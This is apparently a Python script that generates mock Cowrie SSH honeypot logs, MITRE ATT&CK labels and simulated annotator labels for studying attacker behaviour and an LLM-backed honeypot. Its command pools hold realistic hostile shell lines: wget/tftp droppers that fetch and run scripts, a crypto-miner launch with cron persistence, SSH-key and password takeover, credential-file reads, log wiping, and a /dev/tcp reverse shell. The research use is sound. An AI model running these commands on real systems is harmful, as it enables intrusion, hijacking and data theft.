"""Generate realistic mock Cowrie JSON logs + a manually-labeled sample, to run the whole pipeline
before (or without) real attack data.

* 650 sessions with a successful login (+ 250 brute-force-only sessions), 21 days, 7 behaviour
  archetypes (honeypot-check bots, Mirai-like droppers, miners, SSH-key persistence, manual
  credential hunters, defence evasion, scanners/lateral movement)
* events in the exact Cowrie format: session.connect, client.version, client.kex, login.failed/
  success, command.input, command.failed (group A) / llm.response (group B), session.file_download,
  session.closed
* A/B group = common.ab.assign_group(session) — same function as the Cowrie hook; group B
  shows the expected LLM effect (longer sessions, more commands, fewer aborts after checks)
* data/labels/manual_labels.csv: 100 random sessions labeled by two simulated annotators
  (+ adjudicated gold) for Cohen's kappa / precision / recall

python scripts/generate_mock_cowrie.py [--sessions 650] [--failed 250] [--seed 42]
"""
from __future__ import annotations

import argparse
import csv
import hashlib
import json
import os
import random
import sys
from dataclasses import dataclass, field
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
from common.ab import assign_group  # noqa: E402

DATA_DIR = Path(os.environ.get("DATA_DIR", ROOT / "data"))

COUNTRIES = [  # name, code, city, lat, lon, weight
    ("China", "CN", "Beijing", 39.90, 116.40, 22), ("United States", "US", "Ashburn", 39.04, -77.49, 14),
    ("Russia", "RU", "Moscow", 55.75, 37.62, 7), ("Netherlands", "NL", "Amsterdam", 52.37, 4.90, 6),
    ("Germany", "DE", "Frankfurt", 50.11, 8.68, 6), ("Brazil", "BR", "Sao Paulo", -23.55, -46.63, 5),
    ("India", "IN", "Mumbai", 19.08, 72.88, 6), ("Vietnam", "VN", "Hanoi", 21.03, 105.85, 5),
    ("South Korea", "KR", "Seoul", 37.57, 126.98, 5), ("Singapore", "SG", "Singapore", 1.35, 103.82, 4),
    ("Indonesia", "ID", "Jakarta", -6.21, 106.85, 3), ("Hong Kong", "HK", "Hong Kong", 22.32, 114.17, 3),
    ("France", "FR", "Paris", 48.86, 2.35, 3), ("Iran", "IR", "Tehran", 35.69, 51.39, 2),
    ("Ukraine", "UA", "Kyiv", 50.45, 30.52, 2), ("Kazakhstan", "KZ", "Almaty", 43.24, 76.89, 1),
    ("Turkey", "TR", "Istanbul", 41.01, 28.98, 2), ("Taiwan", "TW", "Taipei", 25.03, 121.57, 2),
    ("United Kingdom", "GB", "London", 51.51, -0.13, 2), ("Japan", "JP", "Tokyo", 35.68, 139.69, 2),
]
CLIENTS = ["SSH-2.0-Go", "SSH-2.0-libssh2_1.9.0", "SSH-2.0-libssh_0.9.6", "SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.5",
           "SSH-2.0-PuTTY_Release_0.78", "SSH-2.0-paramiko_3.4.0", "SSH-2.0-AsyncSSH_2.13.0"]
USERS = [("root", 60), ("admin", 9), ("ubuntu", 7), ("postgres", 6), ("test", 4), ("user", 4), ("oracle", 3), ("backup", 3), ("git", 2), ("pi", 2)]
DENIED_PW = {"root": ["root", "123456", "password", "admin"], "admin": ["admin"]}
PASSWORDS = [("123456", 14), ("admin", 8), ("password", 7), ("root", 7), ("12345678", 5), ("1234", 5), ("qwerty", 4),
             ("P@ssw0rd", 4), ("123", 3), ("postgres", 3), ("ubuntu", 3), ("test", 3), ("1qaz2wsx", 2), ("Passw0rd!", 2),
             ("toor", 2), ("abc123", 2), ("backup", 2), ("raspberry", 1), ("oracle", 1), ("default", 1)]


@dataclass
class Cmd:
    line: str
    techs: tuple = ()
    unk: tuple = ()  # sub-commands unknown to Cowrie (A: command.failed, B: llm.response)
    download: str | None = None  # file name downloaded by this line


@dataclass
class Session:
    sid: str
    ip: str
    archetype: str
    start: datetime
    group: str = ""
    login_ok: bool = True
    cmds: list = field(default_factory=list)
    gold: set = field(default_factory=set)


class Gen:
    def __init__(self, seed: int, end: datetime, days: int):
        self.r = random.Random(seed)
        self.end, self.days = end, days
        self.ips: list[tuple[str, tuple]] = []
        for _ in range(420):
            c = self.r.choices(COUNTRIES, weights=[x[5] for x in COUNTRIES])[0]
            ip = f"{self.r.randint(1, 223)}.{self.r.randint(0, 255)}.{self.r.randint(0, 255)}.{self.r.randint(1, 254)}"
            self.ips.append((ip, c))
        self.c2 = [f"{self.r.randint(45, 200)}.{self.r.randint(0, 255)}.{self.r.randint(0, 255)}.{self.r.randint(2, 250)}" for _ in range(25)]

    # ---------------------------------------------------------------- helpers
    def pick(self, items):
        return self.r.choices([i[0] for i in items], weights=[i[1] for i in items])[0]

    def hexs(self, n):
        return "".join(self.r.choice("0123456789abcdef") for _ in range(n))

    def url(self, name):
        return f"http://{self.r.choice(self.c2)}{self.r.choice(['', ':8080', ':80'])}/{name}"

    def sshkey(self):
        body = "".join(self.r.choice("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/") for _ in range(372))
        return f"ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ{body} {self.r.choice(['mdrfckr', 'root@localhost', 'admin@srv'])}"

    # ---------------------------------------------------------------- archetypes
    def recon(self, s: Session) -> list[Cmd]:
        pool = [
            Cmd("uname -a", ("T1082",)), Cmd("uname -s -v -n -r -m", ("T1082",)),
            Cmd("cat /proc/cpuinfo | grep name | wc -l", ("T1082",)), Cmd("nproc", ("T1082",)),
            Cmd("free -m | grep Mem", ("T1082",)), Cmd("lscpu | grep Model", ("T1082",), ("lscpu",)),
            Cmd('echo -e "\\x6F\\x6B"', ("T1497.001",)), Cmd("cat /proc/1/cgroup", ("T1497.001",)),
            Cmd("w", ("T1033",)), Cmd("whoami", ("T1033",)), Cmd("uptime", ("T1082",)),
            Cmd("dmidecode -s system-product-name", ("T1082", "T1497.001"), ("dmidecode",)),
            Cmd("systemd-detect-virt", ("T1497.001",), ("systemd-detect-virt",)), Cmd("which ls", ()),
            Cmd("lspci | grep -i vga", ("T1082",), ("lspci",)),
        ]
        cmds = self.r.sample(pool, self.r.randint(2, 5))
        if self.r.random() < 0.8 and not any(c.unk for c in cmds):
            cmds.append(self.r.choice([c for c in pool if c.unk]))
        p_continue = 0.62 if s.group == "B" else 0.25
        if self.r.random() < p_continue:
            cmds += (self.miner(s) if self.r.random() < 0.5 else self.dropper(s))[-self.r.randint(2, 5):]
        elif self.r.random() < 0.3:
            cmds.append(Cmd("exit"))
        return cmds

    def dropper(self, s: Session) -> list[Cmd]:
        f1, f2 = self.r.choice(["bins.sh", "x86.sh", "ohshit.sh", "8UsA.sh"]), self.r.choice(["tftp1.sh", "tftp2.sh"])
        ip = self.r.choice(self.c2)
        line = (f"cd /tmp || cd /var/run || cd /mnt || cd /root || cd /; wget {self.url(f1)}; chmod 777 {f1}; sh {f1}; "
                f"tftp {ip} -c get {f2}; chmod 777 {f2}; sh {f2}; rm -rf *")
        cmds = [Cmd("enable", (), ("enable",)), Cmd("system", (), ("system",)), Cmd("shell", (), ("shell",)), Cmd("sh"),
                Cmd(f"/bin/busybox {self.r.choice(['MIRAI', 'ECCHI', 'SORA', 'OWARI'])}", ("T1059.004",), ("/bin/busybox",))]
        cmds = cmds[self.r.randint(0, 3):]
        cmds.append(Cmd(line, ("T1105", "T1222.002", "T1059.004", "T1070.004"), (), f1))
        if self.r.random() < 0.4:
            cmds.append(Cmd(f"curl -s {self.url('mips')} -o /tmp/.m; chmod +x /tmp/.m; /tmp/.m ssh.exploit",
                            ("T1105", "T1222.002", "T1059.004"), ("/tmp/.m",), "mips"))
        return cmds

    def miner(self, s: Session) -> list[Cmd]:
        wallet = "4" + self.hexs(64)
        pool_host = self.r.choice(["pool.minexmr.com:4444", "xmr.pool.minergate.com:45700", "pool.supportxmr.com:3333"])
        cmds = [
            Cmd("cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'", ("T1082",)),
            Cmd("free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'", ("T1082",)),
            Cmd("ls -lh $(which ls)", ("T1083",)),
            Cmd("crontab -l", ("T1053.003",)),
            Cmd("nvidia-smi -q | grep 'Product Name'", ("T1082",), ("nvidia-smi",)),
            Cmd("pkill -f kdevtmpfsi; pkill -f kinsing; pkill -f xmrig", ("T1489",)),
            Cmd(f"wget -q {self.url('xmrig.tar.gz')} -O /tmp/.x.tgz", ("T1105",), (), "xmrig.tar.gz"),
            Cmd("mkdir -p /tmp/.x && tar xzf /tmp/.x.tgz -C /tmp/.x", (), ("tar",)),
            Cmd(f"nohup /tmp/.x/xmrig -o stratum+tcp://{pool_host} -u {wallet} -p x --donate-level 1 -B >/dev/null 2>&1 &",
                ("T1496", "T1059.004"), ("nohup",)),
            Cmd('(crontab -l 2>/dev/null; echo "*/5 * * * * /tmp/.x/upd >/dev/null 2>&1") | crontab -', ("T1053.003",)),
        ]
        if self.r.random() < 0.4:
            cmds.insert(5, Cmd("lscpu", ("T1082",), ("lscpu",)))
        return cmds[self.r.randint(0, 2):]

    def persist(self, s: Session) -> list[Cmd]:
        pw = "".join(self.r.choice("ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789") for _ in range(12))
        cmds = [
            Cmd("uname -s -v -n -r -m", ("T1082",)),
            Cmd(f'cd ~ && rm -rf .ssh && mkdir .ssh && echo "{self.sshkey()}">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~',
                ("T1098.004", "T1222.002")),
            Cmd(f'echo "root:{pw}"|chpasswd|bash', ("T1098",)),
            Cmd("cat /etc/passwd", ("T1087.001",)),
        ]
        if self.r.random() < 0.4:
            cmds.append(Cmd("cat /etc/shadow", ("T1003.008",)))
        if self.r.random() < 0.3:
            cmds.append(Cmd(f"useradd -m -s /bin/bash sysadm{self.r.randint(1, 99)}", ("T1136.001",), ("useradd",)))
        if self.r.random() < 0.3:
            cmds += self.evasion(s)[:2]
        return cmds

    def explorer(self, s: Session) -> list[Cmd]:
        pool = [
            Cmd("ls -la", ("T1083",)), Cmd("pwd"), Cmd("cd /opt/backup", ()), Cmd("cat db_backup.sh", ()),
            Cmd("cat /root/.pgpass", ("T1552.001",)), Cmd("cat ~/.aws/credentials", ("T1552.001",)),
            Cmd("cat ~/.bash_history", ("T1552.001",)), Cmd("cat /etc/hosts", ("T1018",)), Cmd("ps aux", ("T1057",)),
            Cmd("netstat -tulpn", ("T1049",)), Cmd("ifconfig", ("T1016",)), Cmd("ip a", ("T1016",), ("ip",)),
            Cmd("df -h", ("T1082",)), Cmd("last", ("T1033",)), Cmd("id", ("T1033",)),
            Cmd("ls -la /var/backups/postgres", ("T1083",)),
            Cmd("find / -name '*.dump' 2>/dev/null", ("T1083",), ("find",)),
            Cmd("psql -h 10.20.4.21 -U backup_ro billing", (), ("psql",)),
            Cmd("aws s3 ls s3://corp-db-backups-eu/", (), ("aws",)),
            Cmd("systemctl status postgresql", (), ("systemctl",)),
            Cmd("crontab -l", ("T1053.003",)), Cmd("cat /etc/cron.d/db-backup", ("T1053.003",)),
            Cmd("tar czf /tmp/b.tgz /var/backups/postgres", (), ("tar",)),
            Cmd("history", ()), Cmd("cat /etc/os-release", ("T1082",)), Cmd("lsb_release -a", ("T1082",), ("lsb_release",)),
            Cmd("grep -ri pass /opt 2>/dev/null", ("T1552.001",), ("grep",)),
        ]
        n = self.r.randint(6, 13)
        if s.group == "B":
            n = int(n * self.r.uniform(1.3, 1.8))
        return [self.r.choice(pool) for _ in range(min(n, 30))]

    def evasion(self, s: Session) -> list[Cmd]:
        return self.r.sample([
            Cmd("history -c", ("T1070.003",)), Cmd("unset HISTFILE", ("T1070.003",)),
            Cmd("export HISTFILE=/dev/null", ("T1070.003",)), Cmd("rm -rf /var/log/wtmp /var/log/lastlog", ("T1070.004",)),
            Cmd("ufw disable", ("T1562.001",), ("ufw",)), Cmd("iptables -F", ("T1562.001",), ("iptables",)),
            Cmd("service apparmor stop", ("T1562.001",), ("service",)), Cmd("chattr -i /etc/passwd", ("T1222.002",), ("chattr",)),
            Cmd("echo 'bash -i >& /dev/tcp/{c2}/4444 0>&1' > /etc/rc.local", ("T1037.004",)),
        ], 4)

    def scanner(self, s: Session) -> list[Cmd]:
        cmds = [Cmd("cat /etc/hosts", ("T1018",)), Cmd("arp -a", ("T1018",), ("arp",)),
                Cmd("ip route", ("T1016",), ("ip",)),
                Cmd("masscan 10.0.0.0/8 -p22 --rate 10000 -oG /tmp/.p", ("T1046",), ("masscan",)),
                Cmd("nmap -sS -p 22,5432 10.20.4.0/24", ("T1046",), ("nmap",)),
                Cmd(f"wget {self.url('scan.tgz')} -O /tmp/s.tgz", ("T1105",), (), "scan.tgz"),
                Cmd("cat ~/.ssh/known_hosts", ("T1018",)), Cmd("ping -c 1 10.20.4.21", ("T1018",), ("ping",))]
        return self.r.sample(cmds, self.r.randint(3, 6))

    ARCHETYPES = [("recon", 24), ("dropper", 24), ("miner", 18), ("persist", 15), ("explorer", 9), ("evasion", 5), ("scanner", 5)]

    # ---------------------------------------------------------------- events
    def make_session(self, login_ok: bool) -> tuple[Session, list[dict]]:
        sid = self.hexs(12)
        ip, c = self.r.choice(self.ips)
        day = self.r.random() * self.days
        start = self.end - timedelta(days=day)
        arche = self.pick(self.ARCHETYPES) if login_ok else "bruteforce"
        s = Session(sid, ip, arche, start, assign_group(sid), login_ok)
        user = self.pick(USERS)
        ev: list[dict] = []
        t = start

        def emit(eventid, **kw):
            ev.append({"eventid": eventid, "timestamp": t.strftime("%Y-%m-%dT%H:%M:%S.%fZ"), "src_ip": ip,
                       "session": sid, "sensor": "db-backup-02", **kw})

        emit("cowrie.session.connect", src_port=self.r.randint(30000, 65000), dst_ip="10.20.4.12", dst_port=22,
             protocol="ssh", message=f"New connection: {ip}")
        t += timedelta(milliseconds=self.r.randint(50, 400))
        human = arche == "explorer"
        emit("cowrie.client.version", version="SSH-2.0-PuTTY_Release_0.78" if human else self.r.choice(CLIENTS))
        emit("cowrie.client.kex", hassh=self.hexs(32))
        # logins
        n_fail = self.r.choice([0, 0, 0, 1, 1, 2, 3]) if login_ok else self.r.randint(1, 6)
        for _ in range(n_fail):
            t += timedelta(seconds=self.r.uniform(0.3, 3))
            pw = self.r.choice(DENIED_PW.get(user, ["root", "123456"]))
            emit("cowrie.login.failed", username=user, password=pw)
        if login_ok:
            t += timedelta(seconds=self.r.uniform(0.3, 3))
            pw = self.pick(PASSWORDS)
            while pw in DENIED_PW.get(user, []):
                pw = self.pick(PASSWORDS)
            emit("cowrie.login.success", username=user, password=pw)
            s.gold.add("T1078")
            cmds = getattr(self, arche)(s)
            for cmd in cmds:
                line = cmd.line.replace("{c2}", self.r.choice(self.c2))
                t += timedelta(seconds=self.r.uniform(3, 40) if human else self.r.uniform(0.15, 2.5))
                emit("cowrie.command.input", input=line, message=f"CMD: {line}")
                s.cmds.append(cmd)
                s.gold.update(cmd.techs)
                for u in cmd.unk:
                    if s.group == "B":
                        lat = self.r.lognormvariate(-0.6, 0.45) * 1000  # ~550 ms median
                        cached = self.r.random() < 0.3
                        lat = lat * 0.05 if cached else min(lat, 2400)
                        t += timedelta(milliseconds=lat)
                        emit("cowrie.llm.response", command=u, latency_ms=round(lat, 1), cached=cached,
                             blocked=False, fallback=lat > 1800, message=f"LLM response to {u}")
                    else:
                        emit("cowrie.command.failed", input=u, message=f"Command not found: {u}")
                if cmd.download:
                    data = f"{cmd.download}-{self.r.randint(0, 40)}".encode()
                    sha = hashlib.sha256(data).hexdigest()
                    t += timedelta(seconds=self.r.uniform(0.5, 4))
                    emit("cowrie.session.file_download", url=self.url(cmd.download), outfile=f"var/lib/cowrie/downloads/{sha}",
                         shasum=sha, destfile=f"/tmp/{cmd.download}")
            if human or (s.group == "B" and self.r.random() < 0.5):
                t += timedelta(seconds=self.r.uniform(5, 90))
        if n_fail >= 2:
            s.gold.add("T1110.001")
        t += timedelta(seconds=self.r.uniform(0.2, 5))
        dur = (t - start).total_seconds()
        emit("cowrie.session.closed", duration=round(dur, 2), message=f"Connection lost after {dur:.1f} seconds")
        return s, ev


def annotate(r: random.Random, gold: set, noise: float, techs: list[str]) -> set:
    lab = set(gold)
    for t in list(lab):
        if t not in ("T1078",) and r.random() < noise:
            lab.discard(t)
    if r.random() < noise:
        lab.add(r.choice(techs))
    return lab


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--sessions", type=int, default=650)
    ap.add_argument("--failed", type=int, default=250)
    ap.add_argument("--seed", type=int, default=42)
    ap.add_argument("--days", type=int, default=21)
    ap.add_argument("--end", default="2026-12-04T23:00:00")
    ap.add_argument("--out", default=str(DATA_DIR / "mock"))
    ap.add_argument("--labels", default=str(DATA_DIR / "labels" / "manual_labels.csv"))
    ap.add_argument("--if-enabled", action="store_true", help="docker: run only if MOCK_DATA=true and no mock yet")
    a = ap.parse_args()

    out = Path(a.out)
    if a.if_enabled:
        if os.environ.get("MOCK_DATA", "false").lower() not in ("1", "true", "yes"):
            print("MOCK_DATA disabled — skipping"); return
        if (out / "cowrie.json").exists():
            print("mock data already present — skipping"); return

    g = Gen(a.seed, datetime.fromisoformat(a.end).replace(tzinfo=timezone.utc), a.days)
    sessions, events = [], []
    for i in range(a.sessions + a.failed):
        s, ev = g.make_session(login_ok=i < a.sessions)
        sessions.append(s)
        events.extend(ev)
    events.sort(key=lambda e: e["timestamp"])

    out.mkdir(parents=True, exist_ok=True)
    with open(out / "cowrie.json", "w", encoding="utf-8") as fh:
        for e in events:
            fh.write(json.dumps(e) + "\n")
    with open(out / "geo_fallback.csv", "w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh)
        w.writerow(["ip", "country", "country_code", "city", "lat", "lon"])
        for ip, c in g.ips:
            w.writerow([ip, c[0], c[1], c[2], round(c[3] + g.r.uniform(-2, 2), 3), round(c[4] + g.r.uniform(-2, 2), 3)])

    # 100 random sessions (with commands) labeled by two simulated annotators + adjudicated gold
    from mitre.rules import TECHNIQUES

    techs = sorted(TECHNIQUES)
    rnd = random.Random(a.seed + 1)
    candidates = [s for s in sessions if s.login_ok and s.cmds]
    sample = rnd.sample(candidates, min(100, len(candidates)))
    lab_path = Path(a.labels)
    lab_path.parent.mkdir(parents=True, exist_ok=True)
    with open(lab_path, "w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh)
        w.writerow(["session", "archetype", "annotator_1", "annotator_2", "gold"])
        for s in sample:
            w.writerow([s.sid, s.archetype, ";".join(sorted(annotate(rnd, s.gold, 0.04, techs))),
                        ";".join(sorted(annotate(rnd, s.gold, 0.08, techs))), ";".join(sorted(s.gold))])
    with open(out / "ground_truth.csv", "w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh)
        w.writerow(["session", "archetype", "ab_group", "login_success", "techniques"])
        for s in sessions:
            w.writerow([s.sid, s.archetype, s.group, s.login_ok, ";".join(sorted(s.gold))])

    n_b = sum(1 for s in sessions if s.login_ok and s.group == "B")
    print(f"{len(sessions)} sessions ({a.sessions} with login, group B={n_b}), {len(events)} events -> {out / 'cowrie.json'}")
    print(f"manual labels (100) -> {lab_path}")


if __name__ == "__main__":
    main()
